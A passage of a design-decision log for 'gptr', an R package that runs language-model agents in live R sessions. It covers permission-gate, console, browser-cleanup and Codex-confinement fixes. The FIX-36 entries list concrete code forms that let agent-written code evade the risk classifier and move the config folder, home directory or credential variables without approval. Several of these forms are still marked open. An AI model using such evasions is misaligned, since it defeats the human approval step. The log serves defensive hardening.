  heading says "some items were not redone". The README says that `replay = "live"` asks again and
  `model =` picks your own model, as a statement may name its turn's model (D-265).
- Status 2026-10-28 (review round 6): a block whose `sha` is the hash written before this rule, of
  the body without each line matching `^[ \t]*## (Steer|Follow-up):( |$)` and nothing trimmed, is
  fresh too, so a live re-ask regenerates a block main (`13a917ff`) recorded whose printed lines end
  in blanks, which read `user-edited` (R6-REG-2). Printed output is split into `#>` lines where code
  is (`doc_split_lines()`), and a document is read so too: `doc_read()` ends a line at a lone `\r`,
  as `readLines()`, editors and `source()` do, so a pasted line cannot hide the next one from gptr,
  and every line gptr writes reads back as written (T6-2, T6-3). Tests: test-doc-blocks.R "a block
  recorded before FIX-33 reads fresh by its untrimmed sha (review round 6)", "a carriage return in
  printed output ends a #> line, as R reads it (review round 6)"; test-doc-io.R "a lone carriage
  return ends a line, as source() reads it (review round 6)".
- Status 2026-10-28 (review round 6 recheck): output that is not valid UTF-8 is written with each
  invalid byte as `<xx>` (`console_utf8()`) before it is split, in every locale; the split stopped
  on it in a UTF-8 locale. Test: test-doc-blocks.R "a carriage return in printed output ends a #>
  line, as R reads it (review round 6)".
- Contract-visible: 04 section 6.4 (`gptr_source()`'s `model`), section 11.5 (`sha`, the body, the
  plan line, one-line bridge digests), section 15.3 IC-48 and IC-49; 03 section 4.3's signature;
  `?gptr_doc`, `?gptr_source`, `?gptr_export`; vignettes script-as-history and interactive-console;
  NEWS.md; the cheat sheet's export line; the README.
- Tests: test-doc-blocks.R "model code cannot record a steer or follow-up line, in any format
  (FIX-33 DOC-1)", "an editor's trim and CRLF model code leave a block fresh (FIX-33 DOC-5)", "a
  call that stopped part-way records the expressions that ran (FIX-33 PERM-5)"; test-doc-replay.R
  "model code never becomes the person's steers when a document is rebuilt (FIX-33)", "a stale turn
  re-asked after a rebuilt turn gets no forged steer (FIX-33 DOC-1)", "a marker-shaped line in model
  or ! code never stops the recording (FIX-33 DOC-2)", "a direct R line that assigns a name again
  makes it and does not use it (FIX-33)", "gptr_source(model =) re-asks every call with another
  model (FIX-33 MM-2)"; test-tool-r.R "record = false never leaves out code that changed objects
  (FIX-33 ALL-3)"; test-doc-export.R "an export leaves out what a prompt was sent with, in both
  formats (FIX-33 DOC-7)", "recorded peter$ member calls export; a nested Peter call is refused
  (review round 2)"; test-mcp-recording.R "plan, non-recording and idle served R add no
  executable history; failed R what ran"; review round 3: test-bridge-sh.R "a bridge digest is one
  line, whatever text the model chose (review round 3)", test-ckpt-rewind.R "/redo's heading says
  some items were not redone (review round 3)", test-doc-replay.R "a rewind makes abandoned blocks
  inert and notes it in the console transcript" (amended: every item counted). Evidence:
  progress/fixes.md FIX-33.

## D-269 - FIX-34 Console findings from the live sessions (2026-10-27)
- Rule (gate, PASTE-4): in every mode the `mode` policy denies `r` code that the evaluator's
  static guard refuses (`eval_guard()` on the call's code in `ctx$envir`: `q()`, `quit()`,
  `readline()`, `menu()` and the rest of `eval_guard_blocked`, a read of standard input, a secret
  marker), with the guard's text as its reason less its leading "Not run: " and its "Nothing was
  evaluated." (review round 1: the console's row says "not run" before it, and the denial ends
  "Nothing in this call ran.", D-267), so no person is asked to approve code that never runs;
  `eval_run()` keeps the guard as the evaluator's backstop. Formerly `q()`, rated level 4,
  made the critical guard ask "Allow r?" in every mode, yolo included, and the evaluator then
  refused it whatever the answer; without a person the run stopped `blocked` with "This action
  always needs a person to approve it: run it interactively", and the yolo notice, NEWS,
  `?gptr_security` and the auto-mode prompt listed quitting R among what a person is asked about.
  They now leave it out, and NEWS and `?gptr_security` say that such code is refused without a
  question. `risk-functions.csv` keeps `q` and `quit` at level 4, so `gptr_risk()` still reports
  them as critical. A `q` the evaluation environment binds to data passes, as in the evaluator
  (D-252).
- Rule (composer, STATIC-3): the Tab or Up that ends a key batch acts as the key when the batch
  holds no newline outside its bracketed pastes, a paste open since an earlier read included
  (`console_unpasted()`); the idle editor's Tab rule uses the same test. Formerly a newline inside
  the markers counted, so a multi-line paste and Tab read together after an in-process r call left
  the Tab in the draft as text.
- Rule (paste echo, PASTE-2): on a macOS terminal `rd$waiting()`'s look at fd 0 makes the BSD tty
  echo the pending rest of a paste again, its last line left on the cursor's row; in a T console it
  then erases that row (`\r\033[K`), so the paste hint at `peter>` and the re-ask at an approval are
  not written after it and readline shows that line once. The pause menu's `? Steer` and
  `? Follow-up` questions take the lines a paste left waiting as the text's later lines (review
  round 1), so a block pasted there is one message; formerly they became the next `peter>` input,
  a `!` line run as R without Enter. Not changed: the menu's key question reads no waiting lines,
  and there the echo comes at no fixed point (before the `not a key` row in the
  lens's runs, before the next chevron in the writer's), so it would take an erase before that row
  and another in the next prompt for a paste at a menu. Status 2026-10-27 (review round 2): the key
  question reads them (`rd$waiting()` after an answer it asked for): a block pasted there is asked
  again as at an approval ("a pasted block is not an answer", the whole block kept in the
  history), so nothing of it is a key, a steer or a follow-up; formerly its first line answered
  (`s`), its second became the steer, and a `!` line later in it ran as R at the next prompt.
  Status 2026-10-27 (review round 3, no code change): that look also erases the echo row at the key
  question, as `rd$waiting()` does wherever it looks, so the pause menu no longer shows a paste's
  echoed last line twice either (pastes of `alpha\nbeta` and `alpha\nbeta\ngamma` without a final
  newline at `? Paused` showed each line once, the last at the next chevron, on `7fe6cff5`, the
  docs verifier's tmux run); 04 sections 15.9 IC-75 and 15.10 IC-76 now state both menu rules.
- Rule (crash advice, PASTE-3): `?peter` and vignette("interactive-console") advise `reset` after
  R is killed or crashes while peter works, which restores the echo and turns bracketed paste off,
  as D-263 and 04 section 15.10 already said; `stty sane` leaves the mode on.
- Not changed (PASTE-1): on macOS a two-line paste without a final newline still answers a
  question with its first line, as IC-75, D-220, `?peter` and the vignette state; only NEWS, which
  left that out and named no platform, is corrected. Its triager's alternative reads the waiting
  input in `tty_drain_mode()` so a partial last line also marks a paste, but that 50 ms read would
  also take a key typed just after Enter as a pasted line and re-ask a typed answer, and Linux,
  where GNU readline hands the lines over one at a time, keeps the limit either way.
- Contract-visible: 03 sections 6.8.1, 6.8.2 and 7.4 (the auto-mode block); 04 sections 7.11
  (`builtin_permissions`), 15.7 IC-67 (`eval_guard()`), 15.9 IC-75 and IC-78 and 15.10 IC-76;
  `?peter`, `?gptr_security`, vignette("interactive-console"); NEWS; the yolo notice and the
  auto-mode prompt.
- Tests: test-perm-gate.R "code the evaluator never runs is refused in every mode, no person asked
  (FIX-34)" (the reason without "Not run: ", review round 1); test-console-interrupt.R "a block
  pasted at the pause menu's steer question is one steer (review round 1)", "a block pasted at the
  pause menu's key question is no answer (review round 2)";
  test-console-input.R "a Tab after a bracketed paste in one read is the key: its
  newlines are text (FIX-34)" and "a bracketed paste at the prompt's editor stays in the draft until
  Enter (D-263)"; test-console-repl.R "a macOS terminal's look at fd 0 erases the row its tty echoed
  a paste on (FIX-34)". Evidence: progress/fixes.md FIX-34.

## D-270 - CI-105 The Title and Description from contributor PR #92 (2026-10-28)
- Rule: DESCRIPTION's Title is "Language Model Agents in Live 'R' Sessions" and its Description
  the paragraph that opens "Runs language model agents in an existing 'R' session, where
  generated code can inspect and modify objects already in memory", both from contributor PR #92
  (Gianmarco Bellucci, commit `71ae6e39`), merged into `main` as is. The Title replaces "Language
  Model Agents Inside the Live 'R' Session"; the three checks that pin it changed with it in his
  commit: `description_problems()` in `dev/release/lib.R`, the `dcf_of()` fixture of
  `dev/release/tests/test-description.R` and test-zzz.R's DESCRIPTION test. P01 (Global
  Constraints; Task 1's DESCRIPTION, its test and the Red step), P25 (Global Constraints, Task 5)
  and 05's P01 scope now state the new Title (#94). P01's Task 1 still writes its own first
  Description, which the shipped one had replaced before #92 (CI-104); this entry wins over it,
  as over the Description 05 asks of P01 (per research report 13, section 3). The maintainer merged
  the PR as is and asked that its wording be the gold standard for the rest of the repository
  (CI-105). The Title has 42 characters, is left unchanged by `tools::toTitleCase()` and has no
  period; the Description opens with neither the Title nor the package name.
- Contract-visible: DESCRIPTION's Title and Description, as CRAN, `citation("gptr")` and the
  package site show them; no section of 03 or 04 names either (IC-72 lists the fields P01 writes
  without them).
- Tests: test-zzz.R "DESCRIPTION carries the fields CRAN and the contract require (IC-72)";
  `dev/release/tests/test-description.R` "description_problems() checks the two fields P25 owns and
  guards the others". Evidence: progress/fixes.md CI-105.

## D-271 - FIX-35 The owned browser's close kills helpers that outlast a 2 s grace (2026-10-27)
- Rule: the owned headless Chrome's `release(seconds)` waits at most 2 s (`seconds`, if less) for
  the helpers `close()` recorded by parent link to exit by themselves; if one still runs, it kills
  the recorded helpers with `proc_kill_signalled()` (`ps::ps_kill()`: on Unix SIGTERM, then
  SIGKILL after 200 ms; on Windows `TerminateProcess()`; ps handles carry the creation time, so a
  reused pid is never signalled, and a helper already gone reads `"dead"`) and waits for them in
  the rest of `seconds`. What follows is unchanged (CI-64): a member still running or unknown
  raises "The owned headless browser family did not finish cleanup." and keeps the profile for a
  retry, and the profile is removed only once the family is gone. Without a deadline (`seconds` 0:
  the startup unwind and the retained cleanup job, which record no helpers) nothing changes. This
  amends D-233 ("no bound, grace or deadline changes") and CI-64's measurement that the helpers
  settle in 0.06-0.08 s, which holds on an idle machine only. The reason: under load the macOS
  scheduler starves an orphaned Chrome renderer (parent 1, state RN, priority 4, the background band
  Chrome sets for an idle renderer) after the browser stops, past the shared 10 s close deadline.
  The round 4 flake investigation's logs (test-artifact-app.R, an open-and-close driver and a probe)
  hold 13 such failures from 12 closes, one line being a close's retry 120 s later. In each the
  marker tree was empty and readable and a recorded renderer, runnable at priority 4, lived on under
  parent 1, in one beside an exiting helper. The families settled 20.6 to 169.5 s after the SIGTERM,
  so a 30 s deadline would still have missed 8 of the 12 closes. The failures came at a load average
  of 163 to 371: 11 of the 49 closes under 16 or 32 busy loops (16 cores, 22%) and 1 of the other
  212, under another agent's check at 206; none of the 116 closes logged below 100 failed. Killing
  the recorded helpers still running after the 2 s grace gave 0 failures in 28 closes under 32 busy
  loops at a load average of 315 to 385 (Fisher p = 0.004 against the 11 of 49), each lingering
  helper gone within 0.1 s of the kill. FIX-35's own measurement under 32 and 16 busy loops, the fix
  and the base in alternate blocks: none of the fix's 40 closes (load average 103 to 362) ran out
  `release()`'s deadline or ended "did not finish cleanup", 9 of them killing one helper, gone
  within 0.085 s, though 3 ended "close timed out" before `release()` waited (F2); 4 of the base's
  11 closes ran out that deadline, 3 with "did not finish cleanup" and one behind its check's
  page-load timeout (Fisher p = 0.0013).
- Rule: `artifact_browser()` first retries a pending lease (a startup whose cleanup close failed)
  with `artifact_browser_close()`, and raises "The pending headless browser must finish cleanup
  before opening another." only when that retry fails, the lease kept. Formerly it raised at once,
  so after such a failure every later session check of the R session was HTTP-only and only the
  unload retried the cleanup. A call made while another frame of `artifact_browser()` constructs
  its browser would now close that owner, and the outer frame raises "The cached headless browser
  changed during construction."; gptr makes no such call (the readiness pump runs no tool). The
  cost: while the retry keeps failing, each call runs that close before it raises, up to the
  close's 10 s deadline and longer when F2's walks are slow (the closes that timed out in FIX-35's
  runs took 14.2 to 43.4 s), where formerly it raised at once.
- Not changed: at a load average of 260 and more the process-table walks of the close
  (`proc_children()`, `proc_tree()`) can take 12-28 s (at 280 and more in that investigation) and
  use up the deadline by themselves; in FIX-35's runs 4 of 33 closes under 32 busy loops ended
  "close timed out" so, one after 14.0 s in `proc_children()` (FIX-35 F2; closed by D-300).
- Contract-visible: none of 03 and 04 states the owned browser's close or its helpers (D-233's rows
  are `kill_all()`'s); a session check reports "HTTP-only check: the headless browser failed" less
  often, after a close or a failed startup under load.
- Tests: test-artifact-browser-launch.R "artifact browser close waits for its unmarked helpers
  before removing the profile" (a helper that exits, one killed after the grace and one that
  survives the kill) and "a recorded helper that cannot run is killed after the grace, in the
  deadline (FIX-35)" (a stopped R child); test-artifact-browser-owner.R "opening retries a pending
  owner's cleanup and opens once it settles (FIX-35)". Evidence: progress/fixes.md FIX-35.

## D-272 - FIX-36 Variables that move gptr's own folders are control (2026-10-27)
- Rule: `Sys.setenv()` or `Sys.unsetenv()` in R code, and an `os.environ` write in `peter$py()`
  code, of `R_USER_CONFIG_DIR`, `XDG_CONFIG_HOME`, `APPDATA`, `HOME` or `USERPROFILE` is level 4
  `control`, as one of a provider key, `GPTR_*`, `*_BASE_URL`, `R_ENVIRON_USER`, `R_PROFILE_USER`,
  `R_ENVIRON` or `R_PROFILE` already was: every mode but yolo asks a person, auto included, and
  yolo runs it, as it runs gptr's configuration functions (IC-78). The five decide where
  `tools::R_user_dir("gptr", "config")` (settings, rules, trust decisions, credentials) and
  `user_home()` (which places `~/.Rprofile`, `~/.Renviron` and `~/.R/Makevars`) resolve, so
  moving them moved the control path class (IC-54) with them. The names match on every OS, one
  rule with no OS branch. This amends the control list of D-132 and 03 section 6.8.1 as the code
  names it (`risk_control_env`), which 04 IC-53 item 3 gave as `GPTR_*` and provider keys only.
- Rule (not control): the variables of the cache (`R_USER_CACHE_DIR`, `XDG_CACHE_HOME`,
  `LOCALAPPDATA`) and data (`R_USER_DATA_DIR`, `XDG_DATA_HOME`) folders stay level 2: a write into
  those folders is the `outside` path class, level 3, so moving them gives model code nothing it
  cannot do where they are. `R_USER` stays level 2: R reads it for `~` on Windows once, at
  startup, and gptr never.
- Formerly each of the five was level 2 `session`, which auto runs, so one call could point gptr
  at a folder of the model's choice for the next run.
- Not covered (Open): `withr::local_envvar()` and `withr::with_envvar()` (withr has no row: level
  1 `unlisted`) and a name the code computes (a level-3 `dynamic` row), for every control
  variable.
- Contract-visible: 03 section 6.8.1; 04 section 15.4 IC-53 item 3; `?gptr_options`,
  `?gptr_security`; NEWS.
- Tests: test-perm-classify.R "a variable that moves gptr's config folder or the home is control
  (FIX-36)"; test-perm-gate.R "auto asks before model code moves gptr's config folder or the home
  (FIX-36)". Evidence: progress/fixes.md FIX-36.
- Status 2026-10-27 (review round 1): one rule for an R name the classifier cannot read: a
  `Sys.setenv()` or `Sys.unsetenv()` whose names it cannot fold, such as a computed name or
  `Sys.setenv` handed to `do.call()`, is level 4 `control`, not 3 `dynamic`, and a name held in a
  name the code assigns is folded. Names match in any letter case (`risk_control_name()`), as
  Windows and Python there read them, on every OS. `readRenviron()` and `dotenv::load_dot_env()`,
  which set variables from a file, are level 4 `control`. So "a name the code computes" above is
  closed for R. Still not covered (Open), each level 3 or lower, which auto runs: withr's two
  functions, a Python name the code computes (level 3 `session`, not `dynamic`), an alias of
  `os.environ`, Python run through 'reticulate', and `Sys.setenv` reached by a computed name or
  through an environment (`get("Sys.setenv")`, `baseenv()$Sys.setenv`).
- Tests (review round 1): test-perm-classify.R "a control name in any case, unread, or set from a
  file is control (review round 1)"; test-perm-gate.R's FIX-36 test also runs `do.call()` and
  `readRenviron()`.
- Status 2026-10-27 (review round 2): `peter$knit("python", code)`, which runs its code through
  `peter$py()`, is read as `peter$py()` is, at least level 3 (04 section 9.4's `knit` row;
  formerly a flat level 3 `process` in R code and in the member's risk), and
  `withr::local_envvar()` and `withr::with_envvar()` are read as `Sys.setenv()` is (two `withr`
  rows at level 2 `session`; the names of `...` and of a `c()` or `list()` passed as `.new` or
  `new`). Formerly withr's two were level 1 `unlisted`, and given a `.local_envir` that is not a
  running call's frame the change lasted for the session. Still not covered (Open), each level 3
  or lower, which auto runs: code in a file R runs (`source()`, `sys.source()`,
  `eval(parse(file = ))`); `Sys.setenv()` reached by a computed name, through a list or an
  environment, or handed to another function (`get("Sys.setenv")`, `baseenv()$Sys.setenv`,
  `with(list(f = Sys.setenv), ...)`, `assign("f", Sys.setenv)`, `identity(Sys.setenv)`); a Python
  write whose name the code computes, that reaches `os.environ` by another name
  (`e = os.environ`, `getattr(os, "environ")`) or through `ctypes`, or that passes
  `os.environ.update()` lower-case keyword names; Python run through 'reticulate'.
- Contract-visible (review round 2): 03 section 6.8.1; 04 sections 9.4 (`knit`) and 15.4 IC-53
  item 3; `?gptr_options`, `?gptr_security`; NEWS; risk-functions.csv's two `withr` rows.
- Tests (review round 2): test-perm-classify.R "peter$knit()'s python engine is read as
  peter$py() is (FIX-36 review round 2)", "withr's variable setters are read as Sys.setenv() is
  (FIX-36 review round 2)"; test-perm-gate.R "auto asks before peter$knit()'s python moves gptr's
  config folder (FIX-36 round 2)", "auto asks before withr moves gptr's config folder for the
  session (FIX-36 round 2)".
- Status 2026-10-28 (review round 3): the arguments of `Sys.setenv()`, `Sys.unsetenv()`,
  `withr::local_envvar()` and `withr::with_envvar()` are read as R matches them (exactly, then in
  part before `...`, then by position; withr's formals as the classifier writes them when withr
  is not loaded), and `Sys.unsetenv()`'s `x` as values, so a part name of `.new` or `new`
  (`.n =`, `. =`, `n =`) or `Sys.unsetenv(x = )` that names a control variable is level 4
  `control`, and a call R cannot match counts as one whose names the code computes. Formerly
  these were level 2 `session`, which auto runs. The rules above and the Open list are unchanged.
- Tests (review round 3): test-perm-classify.R "a variable setter's arguments are matched as R
  matches them (FIX-36 review round 3)"; test-perm-gate.R "auto asks before a named or
  part-named argument moves the folder (FIX-36 round 3)".
- Status 2026-10-28 (review round 4): a call of a helper the classifier folds (`c()`,
  `paste0()`, `file.path()` and the others of `risk_base_helpers`, and a `list()` holding withr's
  variables) is one the code computes when the code assigns the helper's name or the helper found
  from the environment the code would run in is not base R's: a variable name built with it is
  one the classifier cannot read, so level 4 `control`, as is a `c()` or `list()` of the code's own
  passed as withr's `.new` or `new`. Formerly such a call was folded as base R's, so
  `paste0 = function(...) "R_USER_CONFIG_DIR"` and then `Sys.unsetenv(x = paste0("T", "Z"))`, in
  one call or in two turns, was level 2 `session`, which auto runs. The same rule makes a command
  built with such a helper a level-3 `dynamic` row and a `setwd()` directory one the code computes
  (level 4). Round 2's Open list holds for `Sys.unsetenv()`, `withr::local_envvar()` and
  `withr::with_envvar()` as it does for `Sys.setenv()`: each reached by a computed name, through a
  list or an environment, or handed to another function (`get("Sys.unsetenv")`,
  `asNamespace("withr")$local_envvar`, `with(list(f = withr::with_envvar), ...)`,
  `assign("f", Sys.unsetenv)`, `identity(withr::local_envvar)`) is level 3 or lower, which auto
  runs, as `?gptr_security` now says.
- Contract-visible (review round 4): 03 section 6.8.1; `?gptr_risk`, `?gptr_security`.
- Tests (review round 4): test-perm-classify.R "a helper the code or the session binds is one the
  code computes (FIX-36 round 4)" and the round 3 test's rows of an exact `.new` beside a part
  name; test-perm-gate.R "auto asks before a helper the code or the run binds names the folder
  (FIX-36 round 4)".
- Status 2026-10-28 (review round 5): the provider names of the control list come from the
  registry (`risk_control_env()`): every registered provider's `auth` names (an optional key's
  too) and `compat$base_url_env`, with the key pair a `bedrock-converse` provider signs with
  (`AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY`, `AWS_SESSION_TOKEN`), R's startup variables and the
  five folder variables. So `AWS_REGION` and `AWS_DEFAULT_REGION` (which place Bedrock's endpoint),
  `AI_GATEWAY_API_KEY` (vercel-jev's key) and the key pair, formerly level 2 `session`, are
  `control`, as is a variable that a provider the person registers reads. A Python environment
  write whose name (a subscript, or the first argument of `putenv()`, `unsetenv()`, `setdefault()`,
  `pop()` or the item methods) is not a plain string literal (an escape, adjacent literals, a name
  the code computes) is `control`, as an R name the classifier cannot read is; formerly level 3.
  Still not read, each level 3 or lower: a Python write through an alias of `os.environ` or
  `ctypes`, or one that passes `os.environ.update()` a mapping the code computes or keyword names
  not all in upper case. Contract-visible: 03 section 6.8.1; 04 section 15.4 IC-53 item 3;
  `?gptr_options`, `?gptr_security`. Tests: test-risk-forms.R "a variable a registered provider
  reads is control (review round 5)", "a Python variable name it cannot read in an environment
  write is control (round 5)". Evidence: progress/fixes.md FIX-36.
- Status 2026-10-28 (review round 5 verification): a Python environment subscript is read to its
  matching bracket, over lines, with strings and nested brackets read whole, so a write whose
  subscript holds brackets (`os.environ[keys[0]] = d`), formerly not seen as a write (level 2), is
  `control`; every augmented operator (`%=`, `**=`) assigns; and a name that only ends in
  `environ` (`my_environ`) is not read as `os.environ` (since round 5 its write through a computed
  key was level 4). Tests: test-risk-forms.R "a Python variable name it cannot read in an
  environment write is control (round 5)". Evidence: progress/fixes.md FIX-36.
- Status 2026-10-28 (review round 6): the names the `cli-claude` and `cli-codex` child
  environments keep for the `claude` and `codex` command-line tools (`CLAUDE_CODE_OAUTH_TOKEN`,
  `CLAUDE_CONFIG_DIR`, `CLAUDE_CODE_GIT_BASH_PATH`, `CODEX_HOME`) join the control list, formerly
  level 2 `session` although `?gptr_options` called a variable a provider reads control.
  `paste()`, `paste0()`, `file.path()` and `c()` are folded with every argument as R passes it:
  `paste0()`'s `sep` is a part, `collapse` and `fsep` join the parts, and a `collapse` is also
  read as each value, which may be one of a name's several values (formerly `paste0()` dropped
  `sep`, and `collapse` and `fsep` were parts, so `file.path("R_USER", "CONFIG_DIR", fsep = "_")`
  and `Sys.unsetenv(x = paste0("R_USER_", sep = "CONFIG_DIR"))` were level 2 `session`). The rule
  of round 4 sees a helper the code binds with `=`, `<-` or `<<-`, as a formal or as a `for`
  variable only: one bound with `assign()`, `delayedAssign()`, `makeActiveBinding()`,
  `list2env()` or `attach()`, or in a list given to `with()` or `within()`, is read as base R's
  (level 2 for such a variable name, which auto runs), as `?gptr_security`, `?gptr_risk` and 03
  section 6.8.1 now say. Contract-visible: 03 section 6.8.1; 04 section 15.4 IC-53 item 3;
  `?gptr_options`, `?gptr_security`, `?gptr_risk`. Tests: test-risk-forms.R "a variable the
  claude and codex CLIs keep is control, as a provider's key (round 6)", "paste(), paste0() and
  file.path() are folded with their arguments as R passes them". Evidence: progress/fixes.md
  FIX-36.
- Status 2026-10-28 (review round 6 verification): a `collapse` in `paste()` or `paste0()` is
  also read as each value only when a part holds a name or R's working directory (round 6 did so
  for literals too, which made `system(paste(c("python3", "--version"), collapse = " "))` level 3
  instead of 0). The rule of round 4 counts a helper's bare name; a helper assigned into an
  environment (`e$paste0 = f`, `.GlobalEnv[["paste0"]] = f`) is read as base R's, level 2 for such
  a variable name, as `?gptr_security`, `?gptr_risk` and 03 section 6.8.1 now say.
  `?gptr_options` and `?gptr_security` call round 6's CLI names the variables gptr keeps for the
  `claude` or `codex` tool (its login, its folder or the path of Git Bash). Contract-visible: 03
  section 6.8.1; `?gptr_options`, `?gptr_security`, `?gptr_risk`. Tests: test-risk-forms.R
  "paste(), paste0() and file.path() are folded with their arguments as R passes them".
  Evidence: progress/fixes.md FIX-36.
- Status 2026-10-28 (review round 6, the gate writer): `do.call()` of a function written out that
  the code does not bind, with a `list()` or `c()` of base R written out, and `rlang::exec()` of
  such a function, are read as the call they make, so `do.call(Sys.setenv, list(TZ = "UTC"))` is
  level 2 `session` (round 1 made it 4 `control`, which auto asked, while `?gptr_security` said
  level 3 or lower) and `do.call(Sys.setenv, list(R_USER_CONFIG_DIR = d))` stays 4. A setter handed
  to `lapply()`, `Map()` or a `do.call()` whose list the classifier cannot read still passes names
  it cannot read, level 4 `control`; one handed to a function the classifier does not know calls it
  (`identity()`, `assign()`, a function of your own) stays level 3 or lower, as `?gptr_security` now
  says. Python code is read as Python joins it: a backslash at a line's end joins the next line and
  a parenthesised `os.environ` or `environb` name is the name, so `os.environ\<newline>['HOME'] = d`
  and `(os.environ)['HOME'] = d` are `control` (formerly level 1 or 2). Contract-visible: 03 section
  6.8.1; 04 section 15.4 IC-53 item 3; `?gptr_security`. Tests: test-risk-forms.R "do.call() of a
  list written out and rlang::exec() are read as the call (round 6)", "Python code is read as Python
  joins its lines and names (review round 6)"; test-perm-classify.R's round 1 row. Evidence:
  progress/fixes.md FIX-36.
- Status 2026-10-28 (review round 6, the gate verifier): Python code is read as Python joins it
  outside a comment only: a backslash at the end of a comment joins nothing, as Python never
  continues one, so `# note \<newline>os.environ[k] = d` is `control` again (the round 6 line above
  joined every backslash, making it level 3 `session`, which auto ran). The names passed to a
  setter handed to `lapply()`, `Map()`, `do.call()` or another function the classifier knows calls
  it, such as `sapply()` or `purrr::map()`, are ones it cannot read, level 4 `control`; the round 6
  line above and `?gptr_security` named only the first three. Contract-visible: 03 section 6.8.1;
  `?gptr_security`. Tests: test-risk-forms.R "Python code is read as Python joins its lines and
  names (review round 6)". Evidence: progress/fixes.md FIX-36.

## D-273 - P29 Names: gptr_tailor() and gptr_coach(); a harness is class gptr_harness (2026-10-28)
- Rule: the two new exports are `gptr_tailor()`, which builds a harness by hand, and `gptr_coach()`, which
  improves a harness's coaching by running the task; both keep the `gptr_` prefix (D-28 unchanged), and `peter()`
  stays the single gateway (S-1). The object both return is a harness: a function of class
  `c("gptr_harness", "function")`, called exactly like `peter()`. The starting harness of `gptr_coach()` is
  `harness =`, and no argument of `gptr_coach()` shares a name with one of `peter()`'s.
- Contract-visible: 04 sections 14.1 and 15.11 IC-83, IC-84; 03 sections 3.2, 4.4 and 6.19.
- Tests: test-gptr-tailor.R "gptr_tailor() returns a harness built on peter (08 3.1)"; test-gptr-coach.R
  "Harness2's demo: the coach writes the fix, which is kept (4 runs, 3 coaches)". Evidence: progress/P29.md
  Tasks 6 and 9.

## D-274 - P29 Codex coaching with a reduced tool set is a supported route; the live test decides (2026-10-28)
- Rule: runs, coaches and the judge may use Codex on a ChatGPT plan with Codex's own tools switched off
  (`pcli_codex_off`, `pcli_codex_confine`), a run acting only through gptr's tools over the relay and a coach with
  none (IC-88). Whether the ChatGPT-plan backend accepts the reduced tool set and the strict `--output-schema` is
  decided by the live test. A refused request ends the session with Codex's own error by name ("Codex reported an
  error: <its text>", class `provider`, or `plan_limit` for a usage limit); gptr never falls back to Codex's own
  shell.
- Contract-visible: 04 section 15.11 IC-88.
- Tests: test-cli-codex.R "a confined exec is ephemeral, read-only, without Codex's own tools, and hooked", "a step
  outside gptr's tools stops a confined exec at once"; live (2026-10-28, Codex 0.157.1 on a ChatGPT plan):
  test-live-cli.R "a codex coach has no tools and answers through the strict reply schema" passes, so the
  backend accepts the reduced tool set and the strict schema, and test-live-coach.R "gptr_coach() on a Codex
  plan ..." completes a coaching call. Evidence: progress/P29.md Task 5 and Live tests.

## D-275 - P29 Coached Codex runs act without Codex's own shell (2026-10-28)
- Rule: accepted. A run on Codex acts only through gptr's tools: `r` runs R code and `peter$sh()` reaches the shell
  through `r`, both risk-checked, fenced and tallied. Any other Codex step fails the session
  (`gptr_error_cli_check`), and each denial in the hook's log counts as a refused step. The live calibration (08
  P29h) measures how well runs do this way; the checks are not traded for quality.
- Contract-visible: 04 section 15.11 IC-88.
- Tests: test-cli-codex.R "a confined run reports each hook denial as a refused step and still completes";
  live (2026-10-28): test-live-cli.R "Codex in a non-git temporary directory calls the gptr r tool" and "a codex
  run in the coaching role acts only through gptr's tools" pass. Evidence: progress/P29.md Task 5 and Live tests.

## D-276 - P29 Codex coaching sessions keep no logs: --ephemeral and history.persistence none (2026-10-28)
- Rule: every confined exec passes `--ephemeral` and `-c history.persistence="none"` (in `pcli_codex_confine`, so
  the preflight's `codex features list` runs with it too) and is never resumed: a follow-up (a coach's retry, a
  review reminder) is a fresh exec that carries gptr's instructions and the whole history. A live test is to look
  for a canary from the prompt among the files changed under `CODEX_HOME`, by name and match count only; if Codex
  still writes the prompt, 08 honest limit 7 says so.
- Contract-visible: 04 section 15.11 IC-88.
- Tests: test-cli-codex.R "under a coaching role build() never resumes and sends the whole history"; live
  (2026-10-28): test-live-coach.R "gptr_coach() on a Codex plan leaves no prompt in CODEX_HOME (D-276)" passes:
  21 to 30 files under `CODEX_HOME` changed across runs and none held the canary, so 08 honest limit 7 needs no
  amendment. Evidence: progress/P29.md Task 5 and Live tests.

## D-277 - P29 Plan CLIs are checked against a minimum version, never an exact list (2026-10-28)
- Rule: `pcli_coach_min` is claude 2.1.296 and codex-cli 0.157.1, the oldest versions coaching was tested with.
  `pcli_coach_preflight()` refuses an older CLI (`gptr_error_model_refused`, reason `cli_version`), runs a newer
  one with a one-time notice, and caches a passing preflight per CLI path and version. Claude Code updates itself
  and gptr ships through CRAN, so an exact list would refuse coaching after every update; the per-session checks,
  which fail closed, protect a newer CLI.
- Contract-visible: 04 section 15.11 IC-88.
- Tests: test-cli-common.R "a plan CLI's preflight runs once per path and version; a newer one gets a notice".
  Evidence: progress/P29.md Task 5.

## D-278 - P29 A coaching run's result is plain JSON, never readRDS() (2026-10-28)
- Rule: a coaching child writes its result as JSON (`plain_encode()`); the parent reads it with `json_decode()`,
  caps its size (64 MiB), depth (20), lengths (1e6) and values (1e5), rejects unknown keys and types, and rebuilds
  only logical, integer, double, character, factor, Date, POSIXct, data frame and list values (`plain_decode()`),
  anything else arriving as its printed summary. It never calls `readRDS()` or `jsonlite::unserializeJSON()` on a
  child's output. Reason: an `.rds` file can hold a promise, and before R 4.4 one crafted so that `readRDS()`
  returns it runs any code when touched (CVE-2024-27322); R 4.4 refuses such a promise only at the top level of the
  file, and on every version `readRDS()` can load packages the file names and return functions and active
  bindings that run code. So coaching works on every supported R version (4.2 and later). The job still goes from
  parent to child as an `.rds` spec in a private 0700 folder (the trusted direction).
- Contract-visible: 04 section 15.11 IC-86.
- Tests: test-gptr-child.R "plain data round-trips exactly (08 section 3.3)", "closures, environments, S4 and other
  classes travel as printed summaries", "the parent refuses unknown keys, types, classes and sizes". Evidence:
  progress/P29.md Task 7.

## D-279 - P29 The coaching child reuses the worker's helpers through contract edges (2026-10-28)
- Rule: `R/gptr-child.R` (area `gptr`, L6) starts each job through a new `child` entry of
  `proc_rscript()` beside `worker_main()` and reuses P19's helpers instead of copying them:
  `subagent_schedule()`, `subagent_limit()`, `worker_registry()`, `worker_registry_apply()`,
  `worker_spec_revive()` and `worker_key_provider()`, with P11's `perm_rules_effective()`;
  `R/gptr-tailor.R` uses P11's `rule_hit()`, `rule_glob_re()` and `risk_table()` and P10's
  `walk_tree()`. These 11 calls, with P17's `skill_discover()` (D-288) 12, are contract edges of the
